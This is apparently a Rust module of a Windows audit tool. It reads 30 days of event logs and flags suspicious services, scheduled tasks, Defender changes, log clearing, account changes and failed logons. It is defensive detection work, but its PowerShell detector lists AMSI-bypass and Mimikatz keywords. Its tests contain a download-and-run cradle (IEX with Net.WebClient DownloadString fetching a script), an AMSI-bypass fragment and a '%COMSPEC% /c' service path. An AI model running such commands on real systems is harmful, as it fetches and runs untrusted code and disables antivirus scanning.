//! The important entries of the Windows event logs over the last 30 days: services installed,
//! scheduled tasks created, what Microsoft Defender found and protections turned off, logs
//! cleared, accounts created or added to powerful groups, Remote Desktop logons, bursts of failed
//! logons, and the PowerShell script blocks Windows flags. One system item per event ("events"),
//! failed logons grouped by day and account.
//!
//! The Security log can be read only by administrators: without them, one item keyed
//! "<log> (could not be read)" says so, and comparisons leave that log out when only one of the
//! two snapshots could read it.

use std::collections::BTreeMap;

use super::important_events::{read_events, EventQuery, EventRecord};
use crate::model::{Change, ChangeKind, SysItem, UNREADABLE};
use crate::rules;

/// How far back the logs are read.
pub const DAYS: u32 = 30;

const SYSTEM: &str = "System";
const SECURITY: &str = "Security";
const DEFENDER: &str = "Microsoft-Windows-Windows Defender/Operational";
const TASKS: &str = "Microsoft-Windows-TaskScheduler/Operational";
const POWERSHELL: &str = "Microsoft-Windows-PowerShell/Operational";

const QUERIES: &[EventQuery] = &[
    EventQuery { channel: SYSTEM, ids: &[7045, 104], filter: "", level_max: 0, max: 300 },
    EventQuery { channel: SECURITY, ids: &[1102, 4698, 4720, 4728, 4732, 4756], filter: "", level_max: 0, max: 300 },
    EventQuery { channel: SECURITY, ids: &[4624], filter: "EventData[Data[@Name='LogonType']='10']", level_max: 0, max: 100 },
    EventQuery { channel: SECURITY, ids: &[4625], filter: "", level_max: 0, max: 5000 },
    EventQuery { channel: DEFENDER, ids: &[1116, 1117, 5001, 5007, 5010, 5012], filter: "", level_max: 0, max: 300 },
    EventQuery { channel: TASKS, ids: &[106], filter: "", level_max: 0, max: 200 },
    EventQuery { channel: POWERSHELL, ids: &[4104], filter: "", level_max: 3, max: 50 },
];

/// Failed logons of one account on one day from this many on deserve a look.
const MANY_FAILURES: u64 = 10;
/// Longest text kept from one field of an event (script blocks, task definitions).
const MAX_FIELD: usize = 600;

/// Groups whose members have power over the PC, by well-known SID (their names depend on the
/// language of Windows).
const POWERFUL_GROUPS: &[&str] = &[
    "S-1-5-32-544", // Administrators
    "S-1-5-32-551", // Backup Operators
    "S-1-5-32-555", // Remote Desktop Users
    "S-1-5-32-578", // Hyper-V Administrators
    "S-1-5-32-580", // Remote Management Users
];

/// What an event means, in a few words.
fn label(channel: &str, id: u32) -> &'static str {
    match (channel, id) {
        (SYSTEM, 7045) => "Service installed",
        (SYSTEM, 104) | (SECURITY, 1102) => "Event log cleared",
        (SECURITY, 4698) | (TASKS, 106) => "Scheduled task created",
        (DEFENDER, 1116) => "Microsoft Defender detected a threat",
        (DEFENDER, 1117) => "Microsoft Defender acted against a threat",
        (DEFENDER, 5001) => "Microsoft Defender real-time protection turned off",
        (DEFENDER, 5007) => "Microsoft Defender settings changed",
        (DEFENDER, 5010) => "Microsoft Defender scanning for spyware turned off",
        (DEFENDER, 5012) => "Microsoft Defender scanning for viruses turned off",
        (SECURITY, 4720) => "User account created",
        (SECURITY, 4728 | 4732 | 4756) => "Account added to a group",
        (SECURITY, 4624) => "Remote Desktop logon",
        (SECURITY, 4625) => "Failed logons",
        (POWERSHELL, 4104) => "PowerShell script block flagged by Windows",
        _ => "Event",
    }
}

/// The data worth keeping, under readable names: (name in the event, shown as).
fn fields(channel: &str, id: u32) -> &'static [(&'static str, &'static str)] {
    match (channel, id) {
        (SYSTEM, 7045) => &[
            ("ServiceName", "Service"),
            ("ImagePath", "Program"),
            ("ServiceType", "Type"),
            ("StartType", "Start mode"),
            ("AccountName", "Account"),
        ],
        (SYSTEM, 104) => &[("Channel", "Cleared log")],
        (SECURITY, 4698) => &[("TaskName", "Task"), ("TaskContent", "Definition")],
        (TASKS, 106) => &[("TaskName", "Task"), ("UserContext", "By")],
        (DEFENDER, 1116 | 1117) => &[
            ("Threat Name", "Threat"),
            ("Severity Name", "Severity"),
            ("Category Name", "Category"),
            ("Path", "Path"),
            ("Process Name", "Process"),
            ("Action Name", "Action"),
        ],
        (DEFENDER, 5007) => &[("Old Value", "Before"), ("New Value", "After")],
        (SECURITY, 4720) => &[("TargetUserName", "Account")],
        (SECURITY, 4728 | 4732 | 4756) => &[("MemberName", "Member"), ("MemberSid", "Member SID"), ("TargetUserName", "Group"), ("TargetSid", "Group SID")],
        (SECURITY, 4624) => &[("TargetUserName", "Account"), ("IpAddress", "From"), ("WorkstationName", "Computer")],
        (POWERSHELL, 4104) => &[("ScriptBlockText", "Script"), ("Path", "File")],
        _ => &[],
    }
}

/// "Security", "Defender", "Task Scheduler", "PowerShell": the log, short.
fn log_name(channel: &str) -> &str {
    match channel {
        DEFENDER => "Microsoft Defender",
        TASKS => "Task Scheduler",
        POWERSHELL => "PowerShell",
        c => c,
    }
}

fn get<'a>(e: &'a EventRecord, name: &str) -> &'a str {
    e.data.iter().find(|(k, _)| k == name).map(|(_, v)| v.trim()).unwrap_or("")
}

/// "DOMAIN\user", or one of them.
fn account(domain: &str, user: &str) -> String {
    match (domain.is_empty() || domain == "-", user.is_empty() || user == "-") {
        (_, true) => String::new(),
        (true, false) => user.to_string(),
        (false, false) => format!("{}\\{}", domain, user),
    }
}

/// Who did it, when the event says.
fn by(e: &EventRecord) -> String {
    account(get(e, "SubjectDomainName"), get(e, "SubjectUserName"))
}

/// What the key of an event names: its service, task, threat, account...
fn subject(it: &SysItem) -> String {
    if let (Some(m), Some(g)) = (it.get("Member"), it.get("Group")) {
        return crate::text::cut(&format!("{} → {}", m, g), 80);
    }
    ["Service", "Task", "Threat", "Account", "Member", "Group", "Cleared log", "File"]
        .iter()
        .find_map(|k| it.get(k).filter(|v| !v.is_empty()))
        .map(|v| crate::text::cut(v, 80))
        .unwrap_or_default()
}

fn item(e: &EventRecord) -> SysItem {
    let what = label(&e.channel, e.id);
    let time = crate::win::format_filetime(e.time);
    let mut it = SysItem::new("events", "");
    it.set("Time", time.as_str());
    it.set("Event", what);
    it.set("Log", log_name(&e.channel));
    it.set("Event ID", e.id.to_string());
    for (name, shown) in fields(&e.channel, e.id) {
        let v = get(e, name);
        if !v.is_empty() && v != "-" {
            it.set(shown, crate::text::cut(v, MAX_FIELD));
        }
    }
    let who = by(e);
    if !who.is_empty() {
        it.set("By", who);
    }
    match (e.channel.as_str(), e.id) {
        (SECURITY, 4624) => it.set("Account", account(get(e, "TargetDomainName"), get(e, "TargetUserName"))),
        (SECURITY, 1102) => it.set("Cleared log", SECURITY),
        // Judged on the whole script, of which only the start is kept
        (POWERSHELL, 4104) => {
            if let Some(c) = script_concern(get(e, "ScriptBlockText")) {
                it.set("Concern", c);
            }
        }
        _ => {}
    }
    // Local accounts added to a group come with their SID only
    if it.get("Member").is_none() {
        if let Some(sid) = it.get("Member SID").map(str::to_string) {
            it.set("Member", super::policies::account_name(&sid).unwrap_or(sid));
        }
    }
    let about = subject(&it);
    it.key = format!(
        "{} · {}{} ({} #{})",
        time,
        what,
        if about.is_empty() { String::new() } else { format!(": {}", about) },
        log_name(&e.channel),
        e.record_id
    );
    it
}

const SCRIPT_AMSI: &str = "PowerShell ran a script that tries to turn off the antivirus scan of scripts (AMSI)";
const SCRIPT_MIMIKATZ: &str = "PowerShell ran a password theft tool (Mimikatz)";
const SCRIPT_DOWNLOAD: &str = "PowerShell downloaded code and ran it";
const SCRIPT_MEMORY: &str = "PowerShell loaded code straight into memory (a way to run malware without a file)";
const SCRIPT_HIDDEN: &str = "PowerShell decoded hidden code and ran it";
const SCRIPT_CONCERNS: &[&str] = &[SCRIPT_AMSI, SCRIPT_MIMIKATZ, SCRIPT_DOWNLOAD, SCRIPT_MEMORY, SCRIPT_HIDDEN];

/// Windows logs as a warning every script block with a word it finds suspicious, and many
/// legitimate tools use such words: these signs are much rarer outside malware.
pub(crate) fn script_concern(script: &str) -> Option<&'static str> {
    let s = script.to_lowercase();
    let any = |words: &[&str]| words.iter().any(|w| s.contains(w));
    let runs = any(&["iex ", "iex(", "|iex", "| iex", "invoke-expression", "[scriptblock]::create"]);
    if any(&["amsiinitfailed", "amsiutils", "amsiscanbuffer"]) {
        Some(SCRIPT_AMSI)
    } else if any(&["invoke-mimikatz", "sekurlsa::", "lsadump::", "kerberos::golden"]) {
        Some(SCRIPT_MIMIKATZ)
    } else if runs && any(&["downloadstring", "downloaddata", "downloadfile", "invoke-webrequest", "invoke-restmethod", "net.webclient", "iwr ", "irm "]) {
        Some(SCRIPT_DOWNLOAD)
    } else if any(&["virtualalloc", "virtualprotect"]) && any(&["createthread", "getdelegateforfunctionpointer"]) {
        Some(SCRIPT_MEMORY)
    } else if s.contains("frombase64string") && (runs || any(&["[reflection.assembly]::load", "gzipstream", "deflatestream"])) {
        Some(SCRIPT_HIDDEN)
    } else {
        None
    }
}

/// Microsoft Defender logs every change of its settings: only exclusions and protections turned
/// off are kept.
fn keep(e: &EventRecord) -> bool {
    if !(e.channel == DEFENDER && e.id == 5007) {
        return true;
    }
    let v = format!("{} {}", get(e, "Old Value"), get(e, "New Value")).to_lowercase();
    v.contains("\\exclusions\\") || v.contains("disable") || v.contains("tamperprotection")
}

/// Failed logons, one item per local day and account: (day, account) -> (count, latest time,
/// sources, logon types).
fn failed_logons(events: &[&EventRecord]) -> Vec<SysItem> {
    #[derive(Default)]
    struct Day {
        count: u64,
        latest: u64,
        from: Vec<String>,
        types: Vec<String>,
    }
    let mut days: BTreeMap<(String, String), Day> = BTreeMap::new();
    for e in events {
        let time = crate::win::format_filetime(e.time);
        let day = time.get(..10).unwrap_or("").to_string();
        let who = account(get(e, "TargetDomainName"), get(e, "TargetUserName"));
        let d = days.entry((day, if who.is_empty() { "(no name)".into() } else { who })).or_default();
        d.count += 1;
        d.latest = d.latest.max(e.time);
        for src in [get(e, "IpAddress"), get(e, "WorkstationName")] {
            if !src.is_empty() && src != "-" && d.from.len() < 5 && !d.from.iter().any(|x| x == src) {
                d.from.push(src.to_string());
            }
        }
        let t = get(e, "LogonType");
        if !t.is_empty() && !d.types.iter().any(|x| x == t) {
            d.types.push(t.to_string());
        }
    }
    days.into_iter()
        .map(|((day, who), d)| {
            let mut it = SysItem::new("events", format!("{} · Failed logons: {} ({})", day, who, log_name(SECURITY)));
            it.set("Time", crate::win::format_filetime(d.latest));
            it.set("Event", label(SECURITY, 4625));
            it.set("Log", log_name(SECURITY));
            it.set("Event ID", "4625");
            it.set("Account", who);
            it.set("Failed logons", d.count.to_string());
            if !d.from.is_empty() {
                it.set("From", d.from.join(", "));
            }
            if !d.types.is_empty() {
                it.set("Logon types", d.types.join(", "));
            }
            it
        })
        .collect()
}

/// The important events of the last DAYS days.
pub fn important_events() -> Vec<SysItem> {
    let scan = read_events(QUERIES, DAYS);
    let mut out: Vec<SysItem> = Vec::new();
    let failures: Vec<&EventRecord> = scan.events.iter().filter(|e| e.channel == SECURITY && e.id == 4625).collect();
    out.extend(scan.events.iter().filter(|e| !(e.channel == SECURITY && e.id == 4625) && keep(e)).map(item));
    out.extend(failed_logons(&failures));
    for (channel, why) in &scan.problems {
        if why.contains("not found on this PC") {
            continue;
        }
        let key = format!("{} log {}", log_name(channel), UNREADABLE);
        if out.iter().any(|i| i.key == key) {
            continue;
        }
        let mut it = SysItem::new("events", key);
        it.set("Log", log_name(channel));
        it.set("Reason", why.as_str());
        out.push(it);
    }
    out
}

/// The logs an item says could not be read.
fn unread_logs(v: &[SysItem]) -> Vec<String> {
    v.iter().filter(|i| i.category == "events" && i.key.ends_with(UNREADABLE)).filter_map(|i| i.get("Log").map(str::to_string)).collect()
}

/// When only one of two snapshots could read a log (the Security log needs administrator
/// rights), both leave it out, so that its events do not show as added or deleted. Returns the
/// logs left out.
pub fn drop_unread(sa: &mut Vec<SysItem>, sb: &mut Vec<SysItem>) -> Vec<String> {
    let (ua, ub) = (unread_logs(sa), unread_logs(sb));
    let mut left: Vec<String> = ua.iter().chain(&ub).filter(|l| !(ua.contains(l) && ub.contains(l))).cloned().collect();
    left.sort();
    left.dedup();
    if left.is_empty() {
        return left;
    }
    for v in [sa, sb] {
        v.retain(|i| i.category != "events" || !i.get("Log").is_some_and(|l| left.iter().any(|x| x == l)));
    }
    left
}

/// Why an event deserves a look.
pub fn reason(it: &SysItem) -> Option<&'static str> {
    if it.key.ends_with(UNREADABLE) {
        return None;
    }
    let id: u32 = it.get("Event ID")?.parse().ok()?;
    let log = it.get("Log").unwrap_or("");
    let lower = |k: &str| it.get(k).unwrap_or("").to_lowercase();
    match (log, id) {
        (SYSTEM, 7045) => {
            let program = lower("Program");
            if rules::script_reason(&program).is_some()
                || program.contains("cmd.exe")
                || program.contains("%comspec%")
                || program.contains("\\admin$")
                || rules::command_files(&program).iter().any(|f| rules::in_user_writable(f))
            {
                Some("A service that runs a command, a script or a program from a user folder was installed")
            } else {
                None
            }
        }
        (SYSTEM, 104) | (SECURITY, 1102) => Some("An event log was cleared (often done to hide what happened)"),
        (SECURITY, 4698) | ("Task Scheduler", 106) => {
            rules::script_reason(&lower("Definition")).map(|_| "A scheduled task that starts a script or an encoded command was created")
        }
        ("Microsoft Defender", 1116 | 1117) => Some("Microsoft Defender found a threat"),
        ("Microsoft Defender", 5001 | 5010 | 5012) => Some("A protection of Microsoft Defender was turned off"),
        ("Microsoft Defender", 5007) if lower("After").contains("\\exclusions\\") => Some("An exclusion was added to Microsoft Defender"),
        ("Microsoft Defender", 5007) if lower("After").contains("disable") && lower("After").ends_with("= 0x1") => {
            Some("A protection of Microsoft Defender was turned off")
        }
        (SECURITY, 4720) => Some("A user account was created"),
        (SECURITY, 4728 | 4732 | 4756) if POWERFUL_GROUPS.iter().any(|g| it.get("Group SID") == Some(g)) => {
            Some("An account was added to a group with power over the PC (administrators, Remote Desktop users...)")
        }
        (SECURITY, 4624) => Some("Someone logged on through Remote Desktop"),
        (SECURITY, 4625) if it.get("Failed logons").and_then(|n| n.parse::<u64>().ok()).is_some_and(|n| n >= MANY_FAILURES) => {
            Some("Many failed logons in one day: someone may be guessing a password")
        }
        ("PowerShell", 4104) => it.get("Concern").and_then(|c| SCRIPT_CONCERNS.iter().find(|x| **x == c).copied()),
        _ => None,
    }
}

/// In a comparison: a new event can deserve a look; events that are gone have aged out of the
/// logs (or a log was cleared, which its own event tells). Failed logons grouped by day change
/// as they come: they deserve a look once they are many.
pub fn classify(c: &mut Change) {
    let now = c.new_item.as_ref().and_then(reason);
    let before = c.old_item.as_ref().and_then(reason);
    match (c.kind, now) {
        (ChangeKind::Added, _) => {
            // Script blocks Windows found suspicious and single failed logons are common
            let minor = matches!(c.new_item.as_ref().and_then(|i| i.get("Event ID")), Some("4104" | "4625"));
            c.noise = now.is_none() && minor;
            if let Some(r) = now {
                c.add_reason(r);
            }
        }
        (ChangeKind::Modified, Some(r)) if before.is_none() => {
            c.noise = false;
            c.add_reason(r);
        }
        _ => c.noise = true,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn event(channel: &str, id: u32, data: &[(&str, &str)]) -> EventRecord {
        EventRecord {
            channel: channel.into(),
            id,
            record_id: 42,
            time: crate::win::filetime_now(),
            data: data.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect(),
            ..Default::default()
        }
    }

    #[test]
    fn events_become_items() {
        let e = event(SYSTEM, 7045, &[("ServiceName", "Updater"), ("ImagePath", r"C:\Users\Bob\AppData\Local\Temp\u.exe"), ("AccountName", "LocalSystem")]);
        let it = item(&e);
        assert!(it.key.contains("Service installed: Updater (System #42)"), "{}", it.key);
        assert_eq!(it.get("Program"), Some(r"C:\Users\Bob\AppData\Local\Temp\u.exe"));
        assert!(reason(&it).is_some());
        let plain = item(&event(SYSTEM, 7045, &[("ServiceName", "Vendor"), ("ImagePath", r"C:\Program Files\Vendor\svc.exe")]));
        assert!(reason(&plain).is_none());
        let psexec = item(&event(SYSTEM, 7045, &[("ServiceName", "x"), ("ImagePath", r"%COMSPEC% /c whoami")]));
        assert!(reason(&psexec).is_some());
        let cleared = item(&event(SECURITY, 1102, &[("SubjectUserName", "bob"), ("SubjectDomainName", "PC")]));
        assert_eq!(cleared.get("By"), Some(r"PC\bob"));
        assert!(reason(&cleared).unwrap().contains("cleared"));
        let admins = item(&event(SECURITY, 4732, &[("MemberSid", "S-1-5-21-1-2-3-1001"), ("TargetUserName", "Administrateurs"), ("TargetSid", "S-1-5-32-544")]));
        assert!(reason(&admins).is_some());
        let users = item(&event(SECURITY, 4732, &[("TargetUserName", "Users"), ("TargetSid", "S-1-5-32-545")]));
        assert!(reason(&users).is_none());
        let excl = item(&event(DEFENDER, 5007, &[("New Value", r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\x = 0x0")]));
        assert!(reason(&excl).unwrap().contains("exclusion"));
        let other = event(DEFENDER, 5007, &[("New Value", r"HKLM\SOFTWARE\Microsoft\Windows Defender\Scan\ScheduleDay = 0x8")]);
        assert!(!keep(&other));
        let off = item(&event(DEFENDER, 5007, &[("New Value", r"HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring = 0x1")]));
        assert!(reason(&off).unwrap().contains("turned off"));
        let cleared_setup = item(&event(SYSTEM, 104, &[("Channel", "Setup"), ("SubjectUserName", "bob")]));
        assert_eq!(cleared_setup.get("Log"), Some("System"));
        assert!(cleared_setup.key.contains("Event log cleared: Setup (System #42)"), "{}", cleared_setup.key);
        assert!(reason(&cleared_setup).is_some());
        let tool = item(&event(POWERSHELL, 4104, &[("ScriptBlockText", "function Write-Result($Json) { [System.Convert]::ToBase64String($b) }")]));
        assert!(reason(&tool).is_none());
        let cradle = item(&event(POWERSHELL, 4104, &[("ScriptBlockText", "IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')")]));
        assert_eq!(reason(&cradle), Some(SCRIPT_DOWNLOAD));
        let amsi = format!("{}[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')", "x".repeat(2000));
        assert_eq!(reason(&item(&event(POWERSHELL, 4104, &[("ScriptBlockText", amsi.as_str())]))), Some(SCRIPT_AMSI));
    }

    #[test]
    fn failed_logons_are_grouped() {
        let mk = |user: &str| event(SECURITY, 4625, &[("TargetUserName", user), ("TargetDomainName", "PC"), ("IpAddress", "10.0.0.9"), ("LogonType", "3")]);
        let mut v: Vec<EventRecord> = (0..12).map(|_| mk("admin")).collect();
        v.push(mk("guest"));
        let refs: Vec<&EventRecord> = v.iter().collect();
        let items = failed_logons(&refs);
        assert_eq!(items.len(), 2);
        let admin = items.iter().find(|i| i.get("Account") == Some(r"PC\admin")).unwrap();
        assert_eq!(admin.get("Failed logons"), Some("12"));
        assert_eq!(admin.get("From"), Some("10.0.0.9"));
        assert!(reason(admin).is_some());
        let guest = items.iter().find(|i| i.get("Account") == Some(r"PC\guest")).unwrap();
        assert!(reason(guest).is_none());
    }

    #[test]
    fn unread_logs_are_left_out_of_comparisons() {
        let mut ev = SysItem::new("events", "2026-12-18 10:00:00 · Remote Desktop logon (Security #1)");
        ev.set("Log", "Security");
        let mut unread = SysItem::new("events", format!("Security log {}", UNREADABLE));
        unread.set("Log", "Security");
        let mut sys = SysItem::new("events", "2026-12-18 10:00:00 · Service installed: x (System #2)");
        sys.set("Log", "System");
        let mut a = vec![unread, sys.clone()];
        let mut b = vec![ev, sys];
        assert_eq!(drop_unread(&mut a, &mut b), vec!["Security".to_string()]);
        assert_eq!(a.len(), 1);
        assert_eq!(b.len(), 1);
    }
}
